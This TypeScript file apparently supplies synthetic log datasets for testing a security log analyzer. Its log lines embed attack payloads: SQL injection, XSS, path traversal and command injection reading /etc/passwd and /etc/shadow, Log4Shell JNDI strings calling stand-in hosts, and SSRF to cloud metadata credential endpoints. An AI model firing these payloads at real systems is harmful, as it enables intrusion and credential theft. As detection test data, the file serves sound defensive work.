import type { LogSourceInput } from '../engine/types.ts';

export interface SampleDataset {
  id:
    | 'mixed_incident'
    | 'cloud_api_idor'
    | 'ufw_ssrf_mix'
    | 'web_recon_sqli'
    | 'ssh_bruteforce'
    | 'healthy_baseline';
  label: string;
  badge: string;
  description: string;
  sources: LogSourceInput[];
}

export const SAMPLE_DATASETS: SampleDataset[] = [
  {
    id: 'mixed_incident',
    label: 'Mixed Breach Simulation',
    badge: 'Multi-File',
    description:
      'Coordinated cross-service breach across Nginx access logs and OpenSSH auth.log: directory recon, double-encoded LFI, SQLi, Log4Shell, SSH brute-force takeover, and sudo failure.',
    sources: [
      {
        name: 'nginx-access.log',
        content: [
          '127.0.0.1 - - [30/Dec/2026:10:00:01 +0000] "GET /healthz HTTP/1.1" 200 18 "-" "kube-probe/1.29"',
          '203.0.113.15 - - [30/Dec/2026:10:00:12 +0000] "GET / HTTP/1.1" 200 4120 "https://google.com" "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_0)"',
          '203.0.113.15 - - [30/Dec/2026:10:00:14 +0000] "GET /api/products?category=books&sort=price HTTP/1.1" 200 940 "-" "Mozilla/5.0"',
          '185.220.101.44 - - [30/Dec/2026:10:01:02 +0000] "GET /.env HTTP/1.1" 404 162 "-" "python-requests/2.31.0"',
          '185.220.101.44 - - [30/Dec/2026:10:01:03 +0000] "GET /.git/config HTTP/1.1" 404 162 "-" "python-requests/2.31.0"',
          '185.220.101.44 - - [30/Dec/2026:10:01:04 +0000] "GET /wp-login.php HTTP/1.1" 404 162 "-" "Gobuster/3.6"',
          '185.220.101.44 - - [30/Dec/2026:10:01:05 +0000] "GET /phpmyadmin/index.php HTTP/1.1" 404 162 "-" "Gobuster/3.6"',
          '185.220.101.44 - - [30/Dec/2026:10:01:06 +0000] "GET /actuator/env HTTP/1.1" 403 140 "-" "Gobuster/3.6"',
          '185.220.101.44 - - [30/Dec/2026:10:01:07 +0000] "GET /adminer.php HTTP/1.1" 404 162 "-" "Gobuster/3.6"',
          '185.220.101.44 - - [30/Dec/2026:10:01:08 +0000] "GET /xmlrpc.php HTTP/1.1" 404 162 "-" "Gobuster/3.6"',
          '185.220.101.44 - - [30/Dec/2026:10:01:09 +0000] "GET /cgi-bin/luci HTTP/1.1" 404 162 "-" "Gobuster/3.6"',
          '185.220.101.44 - - [30/Dec/2026:10:01:10 +0000] "GET /solr/admin/cores HTTP/1.1" 404 162 "-" "Gobuster/3.6"',
          '185.220.101.44 - - [30/Dec/2026:10:01:14 +0000] "GET /static/%252e%252e%252f%252e%252e%252fetc/passwd HTTP/1.1" 400 180 "-" "curl/8.5.0"',
          '198.51.100.77 - - [30/Dec/2026:10:02:10 +0000] "GET /api/users?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users-- HTTP/1.1" 500 512 "-" "sqlmap/1.8.2"',
          '198.51.100.77 - - [30/Dec/2026:10:02:12 +0000] "GET /search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E HTTP/1.1" 200 1200 "-" "Mozilla/5.0"',
          '91.240.118.29 - - [30/Dec/2026:10:02:45 +0000] "GET /api/login?user=$%7Bjndi:ldap://evil.example/a%7D HTTP/1.1" 400 210 "-" "nuclei/3.1"',
          '203.0.113.15 - - [30/Dec/2026:10:05:00 +0000] "GET /dashboard HTTP/1.1" 200 3210 "-" "Mozilla/5.0"',
        ].join('\n'),
      },
      {
        name: 'auth.log',
        content: [
          'Dec 30 10:03:01 prod-bastion sshd[4210]: Failed password for invalid user admin from 45.155.205.91 port 51402 ssh2',
          'Dec 30 10:03:04 prod-bastion sshd[4210]: Failed password for root from 45.155.205.91 port 51410 ssh2',
          'Dec 30 10:03:07 prod-bastion sshd[4210]: Invalid user postgres from 45.155.205.91 port 51419 ssh2',
          'Dec 30 10:03:11 prod-bastion sshd[4210]: Failed password for invalid user ubuntu from 45.155.205.91 port 51428 ssh2',
          'Dec 30 10:03:15 prod-bastion sshd[4210]: Failed password for deploy from 45.155.205.91 port 51439 ssh2',
          'Dec 30 10:03:19 prod-bastion sshd[4210]: Failed password for deploy from 45.155.205.91 port 51444 ssh2',
          'Dec 30 10:03:24 prod-bastion sshd[4210]: Accepted password for deploy from 45.155.205.91 port 51452 ssh2',
          'Dec 30 10:03:35 prod-bastion sudo[4288]: pam_unix(sudo:auth): authentication failure; logname=deploy uid=1001 tty=pts/0 rhost=45.155.205.91 user=root',
          'Dec 30 10:04:10 prod-bastion sshd[4301]: Accepted publickey for ops from 127.0.0.1 port 60112 ssh2',
        ].join('\n'),
      },
    ],
  },
  {
    id: 'cloud_api_idor',
    label: 'Cloudflare, IDOR & Secret Leaks',
    badge: 'API + Cloud',
    description:
      'Modern cloud & API threats: Cloudflare Logpush JSON, sequential IDOR user scraping, and leaked bearer/API credentials inside request URLs.',
    sources: [
      {
        name: 'cloudflare-edge.jsonl',
        content: [
          '{"ClientIP":"185.199.110.42","ClientRequestMethod":"GET","ClientRequestURI":"/api/v1/orders/1001","EdgeResponseStatus":200,"EdgeStartTimestamp":"2026-12-30T15:00:01Z","ClientRequestUserAgent":"python-httpx/0.27"}',
          '{"ClientIP":"185.199.110.42","ClientRequestMethod":"GET","ClientRequestURI":"/api/v1/orders/1002","EdgeResponseStatus":200,"EdgeStartTimestamp":"2026-12-30T15:00:02Z","ClientRequestUserAgent":"python-httpx/0.27"}',
          '{"ClientIP":"185.199.110.42","ClientRequestMethod":"GET","ClientRequestURI":"/api/v1/orders/1003","EdgeResponseStatus":200,"EdgeStartTimestamp":"2026-12-30T15:00:03Z","ClientRequestUserAgent":"python-httpx/0.27"}',
          '{"ClientIP":"185.199.110.42","ClientRequestMethod":"GET","ClientRequestURI":"/api/v1/orders/1004","EdgeResponseStatus":200,"EdgeStartTimestamp":"2026-12-30T15:00:04Z","ClientRequestUserAgent":"python-httpx/0.27"}',
          '{"ClientIP":"185.199.110.42","ClientRequestMethod":"GET","ClientRequestURI":"/api/v1/orders/1005","EdgeResponseStatus":200,"EdgeStartTimestamp":"2026-12-30T15:00:05Z","ClientRequestUserAgent":"python-httpx/0.27"}',
          '{"ClientIP":"185.199.110.42","ClientRequestMethod":"GET","ClientRequestURI":"/api/v1/orders/1006","EdgeResponseStatus":200,"EdgeStartTimestamp":"2026-12-30T15:00:06Z","ClientRequestUserAgent":"python-httpx/0.27"}',
          '{"ClientIP":"198.51.100.90","ClientRequestMethod":"GET","ClientRequestURI":"/callback?api_key=AKIAIOSFODNN7EXAMPLE99&redirect=ok","EdgeResponseStatus":200,"EdgeStartTimestamp":"2026-12-30T15:01:00Z","ClientRequestUserAgent":"Mozilla/5.0"}',
          '{"ClientIP":"198.51.100.90","ClientRequestMethod":"TRACE","ClientRequestURI":"/","EdgeResponseStatus":405,"EdgeStartTimestamp":"2026-12-30T15:01:12Z","ClientRequestUserAgent":"curl/8.4.0"}',
        ].join('\n'),
      },
    ],
  },
  {
    id: 'ufw_ssrf_mix',
    label: 'Cloud SSRF & UFW Sweep',
    badge: 'Cloud + FW',
    description:
      'Demonstrates Cloud Instance Metadata SSRF probes returning HTTP 200/500 alongside Linux UFW firewall port-scan blocks.',
    sources: [
      {
        name: 'cloud-ssrf-ufw.log',
        content: [
          '198.51.100.23 - - [30/Dec/2026:16:00:01 +0000] "GET /api/preview?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ HTTP/1.1" 200 1420 "-" "curl/8.6.0"',
          '198.51.100.23 - - [30/Dec/2026:16:00:08 +0000] "GET /api/proxy?target=http://metadata.google.internal/computeMetadata/v1/ HTTP/1.1" 500 310 "-" "python-httpx/0.27"',
          'Dec 30 16:01:01 cloud-edge kernel: [UFW BLOCK] IN=eth0 OUT= SRC=45.134.26.188 DST=10.0.2.15 LEN=44 PROTO=TCP SPT=49102 DPT=22 WINDOW=1024',
          'Dec 30 16:01:02 cloud-edge kernel: [UFW BLOCK] IN=eth0 OUT= SRC=45.134.26.188 DST=10.0.2.15 LEN=44 PROTO=TCP SPT=49103 DPT=80 WINDOW=1024',
          'Dec 30 16:01:03 cloud-edge kernel: [UFW BLOCK] IN=eth0 OUT= SRC=45.134.26.188 DST=10.0.2.15 LEN=44 PROTO=TCP SPT=49104 DPT=443 WINDOW=1024',
          'Dec 30 16:01:04 cloud-edge kernel: [UFW BLOCK] IN=eth0 OUT= SRC=45.134.26.188 DST=10.0.2.15 LEN=44 PROTO=TCP SPT=49105 DPT=3306 WINDOW=1024',
          'Dec 30 16:01:05 cloud-edge kernel: [UFW BLOCK] IN=eth0 OUT= SRC=45.134.26.188 DST=10.0.2.15 LEN=44 PROTO=TCP SPT=49106 DPT=5432 WINDOW=1024',
          'Dec 30 16:01:06 cloud-edge kernel: [UFW BLOCK] IN=eth0 OUT= SRC=45.134.26.188 DST=10.0.2.15 LEN=44 PROTO=TCP SPT=49107 DPT=6379 WINDOW=1024',
          'Dec 30 16:01:07 cloud-edge kernel: [UFW BLOCK] IN=eth0 OUT= SRC=45.134.26.188 DST=10.0.2.15 LEN=44 PROTO=TCP SPT=49108 DPT=8080 WINDOW=1024',
          'Dec 30 16:01:08 cloud-edge kernel: [UFW BLOCK] IN=eth0 OUT= SRC=45.134.26.188 DST=10.0.2.15 LEN=44 PROTO=TCP SPT=49109 DPT=9200 WINDOW=1024',
          'Dec 30 16:01:12 cloud-edge kernel: [UFW BLOCK] IN=eth0 OUT= SRC=10.0.0.45 DST=10.0.2.15 LEN=44 PROTO=TCP SPT=51000 DPT=8080 WINDOW=1024',
        ].join('\n'),
      },
    ],
  },
  {
    id: 'web_recon_sqli',
    label: 'Web Exploitation & Fuzzing',
    badge: 'Nginx',
    description:
      'Focused HTTP access log showing SQLi, XSS, RCE command injection, sensitive dotfile discovery, and a 34-request L7 flood burst.',
    sources: [
      {
        name: 'nginx-web.log',
        content: [
          '104.28.40.12 - - [30/Dec/2026:14:10:00 +0000] "GET /index.html HTTP/1.1" 200 5400 "-" "Mozilla/5.0"',
          '172.105.88.14 - - [30/Dec/2026:14:10:11 +0000] "GET /api/item?id=5;DROP%20TABLE%20orders-- HTTP/1.1" 500 220 "-" "sqlmap/1.8"',
          '172.105.88.14 - - [30/Dec/2026:14:10:12 +0000] "GET /api/item?id=5%27%20OR%201=1-- HTTP/1.1" 500 220 "-" "sqlmap/1.8"',
          '172.105.88.14 - - [30/Dec/2026:14:10:15 +0000] "GET /api/ping?host=8.8.8.8;cat%20/etc/passwd HTTP/1.1" 400 180 "-" "curl/8.4.0"',
          '172.105.88.14 - - [30/Dec/2026:14:10:18 +0000] "GET /files?name=..%2F..%2F..%2Fetc%2Fshadow HTTP/1.1" 403 190 "-" "curl/8.4.0"',
          '192.0.2.99 - - [30/Dec/2026:14:11:02 +0000] "GET /profile?bio=%3Csvg%20onload=alert(1)%3E HTTP/1.1" 200 840 "-" "Nikto/2.5.0"',
          ...Array.from({ length: 34 }, (_, idx) => {
            const sec = String(Math.floor(idx / 6)).padStart(2, '0');
            return `192.0.2.99 - - [30/Dec/2026:14:11:${sec} +0000] "GET /api/v2/export?page=${idx + 1} HTTP/1.1" 429 95 "-" "ffuf/v2.1"`;
          }),
        ].join('\n'),
      },
    ],
  },
  {
    id: 'ssh_bruteforce',
    label: 'SSH Brute-Force & Stuffing',
    badge: 'auth.log',
    description:
      'Linux OpenSSH authentication log featuring botnet password spraying and direct root password login.',
    sources: [
      {
        name: 'ssh-auth.log',
        content: [
          'Dec 30 08:12:01 edge-gw sshd[1901]: Accepted publickey for alice from 198.51.100.12 port 49100 ssh2',
          'Dec 30 08:12:15 edge-gw sshd[1912]: Failed password for root from 203.0.113.204 port 55101 ssh2',
          'Dec 30 08:12:17 edge-gw sshd[1912]: Failed password for invalid user admin from 203.0.113.204 port 55104 ssh2',
          'Dec 30 08:12:19 edge-gw sshd[1912]: Failed password for invalid user ubuntu from 203.0.113.204 port 55108 ssh2',
          'Dec 30 08:12:21 edge-gw sshd[1912]: Failed password for invalid user test from 203.0.113.204 port 55113 ssh2',
          'Dec 30 08:12:23 edge-gw sshd[1912]: Failed password for invalid user oracle from 203.0.113.204 port 55119 ssh2',
          'Dec 30 08:12:25 edge-gw sshd[1912]: Failed password for git from 203.0.113.204 port 55122 ssh2',
          'Dec 30 08:12:28 edge-gw sshd[1912]: Failed password for root from 203.0.113.204 port 55130 ssh2',
          'Dec 30 08:13:02 edge-gw sshd[1955]: Failed password for root from 198.51.100.88 port 39201 ssh2',
          'Dec 30 08:13:05 edge-gw sshd[1955]: Failed password for root from 198.51.100.88 port 39205 ssh2',
          'Dec 30 08:13:09 edge-gw sshd[1955]: Failed password for root from 198.51.100.88 port 39211 ssh2',
          'Dec 30 08:13:12 edge-gw sshd[1955]: Failed password for root from 198.51.100.88 port 39215 ssh2',
          'Dec 30 08:13:14 edge-gw sshd[1955]: Failed password for root from 198.51.100.88 port 39218 ssh2',
          'Dec 30 08:14:20 edge-gw sudo[2009]: pam_unix(sudo:auth): authentication failure; logname=bob uid=1004 tty=pts/1 rhost=198.51.100.88 user=root',
        ].join('\n'),
      },
    ],
  },
  {
    id: 'healthy_baseline',
    label: 'Healthy Traffic Baseline',
    badge: 'Clean',
    description:
      'Normal web requests and SSH public-key logins with zero security violations—verifies low false-positive rate.',
    sources: [
      {
        name: 'healthy.log',
        content: [
          '198.51.100.10 - - [30/Dec/2026:09:00:01 +0000] "GET / HTTP/1.1" 200 4210 "-" "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5)"',
          '198.51.100.10 - - [30/Dec/2026:09:00:02 +0000] "GET /assets/app.css HTTP/1.1" 200 18420 "https://example.org/" "Mozilla/5.0"',
          '198.51.100.10 - - [30/Dec/2026:09:00:03 +0000] "GET /api/v1/users?sort=asc&limit=20 HTTP/1.1" 200 1290 "-" "Mozilla/5.0"',
          '203.0.113.42 - - [30/Dec/2026:09:01:15 +0000] "POST /api/contact HTTP/1.1" 201 112 "https://example.org/contact" "Mozilla/5.0"',
          '127.0.0.1 - - [30/Dec/2026:09:02:00 +0000] "GET /healthz HTTP/1.1" 200 12 "-" "Prometheus/2.52.0"',
          'Dec 30 09:02:45 prod-app sshd[811]: Accepted publickey for deploy from 198.51.100.10 port 51002 ssh2',
          'Dec 30 09:05:10 prod-app sshd[844]: Failed password for deploy from 203.0.113.42 port 52210 ssh2',
          'Dec 30 09:05:18 prod-app sshd[844]: Accepted password for deploy from 203.0.113.42 port 52212 ssh2',
        ].join('\n'),
      },
    ],
  },
];

export function generateStressLog(lineCount = 5000): string {
  const normalIps = ['203.0.113.15', '203.0.113.42', '198.51.100.10', '104.28.40.12'];
  const attackerIps = ['185.220.101.44', '45.155.205.91', '198.51.100.77', '91.240.118.29'];
  const paths = ['/index.html', '/api/products', '/pricing', '/docs/getting-started', '/assets/app.js'];
  const attackPayloads = [
    '/api/users?id=1%27%20UNION%20SELECT%201,2--',
    '/static/%252e%252e%252fetc/passwd',
    '/.env',
    '/wp-login.php',
    '/search?q=%3Cscript%3Ealert(1)%3C/script%3E',
    '/api/login?q=$%7Bjndi:ldap://evil.test/x%7D',
    '/api/fetch?url=http://169.254.169.254/latest/meta-data/',
  ];

  const out: string[] = [];
  for (let i = 0; i < lineCount; i++) {
    const totalSec = Math.floor(i / 6);
    const min = String(Math.floor(totalSec / 60) % 60).padStart(2, '0');
    const sec = String(totalSec % 60).padStart(2, '0');
    const hr = String(10 + Math.floor(totalSec / 3600)).padStart(2, '0');

    if (i % 25 === 0) {
      const attIp = attackerIps[i % attackerIps.length];
      const payload = attackPayloads[i % attackPayloads.length];
      out.push(
        `${attIp} - - [30/Dec/2026:${hr}:${min}:${sec} +0000] "GET ${payload} HTTP/1.1" 404 170 "-" "nuclei/3.1"`
      );
    } else if (i % 19 === 0) {
      const attIp = attackerIps[i % attackerIps.length];
      const users = ['root', 'admin', 'ubuntu', 'postgres', 'deploy'];
      const user = users[i % users.length];
      out.push(
        `Dec 30 ${hr}:${min}:${sec} prod-node sshd[${4000 + (i % 90)}]: Failed password for ${user} from ${attIp} port ${50000 + (i % 1000)} ssh2`
      );
    } else {
      const ip = normalIps[i % normalIps.length];
      const p = paths[i % paths.length];
      out.push(
        `${ip} - - [30/Dec/2026:${hr}:${min}:${sec} +0000] "GET ${p}?v=${i % 50} HTTP/1.1" 200 1024 "-" "Mozilla/5.0"`
      );
    }
  }

  return out.join('\n');
}
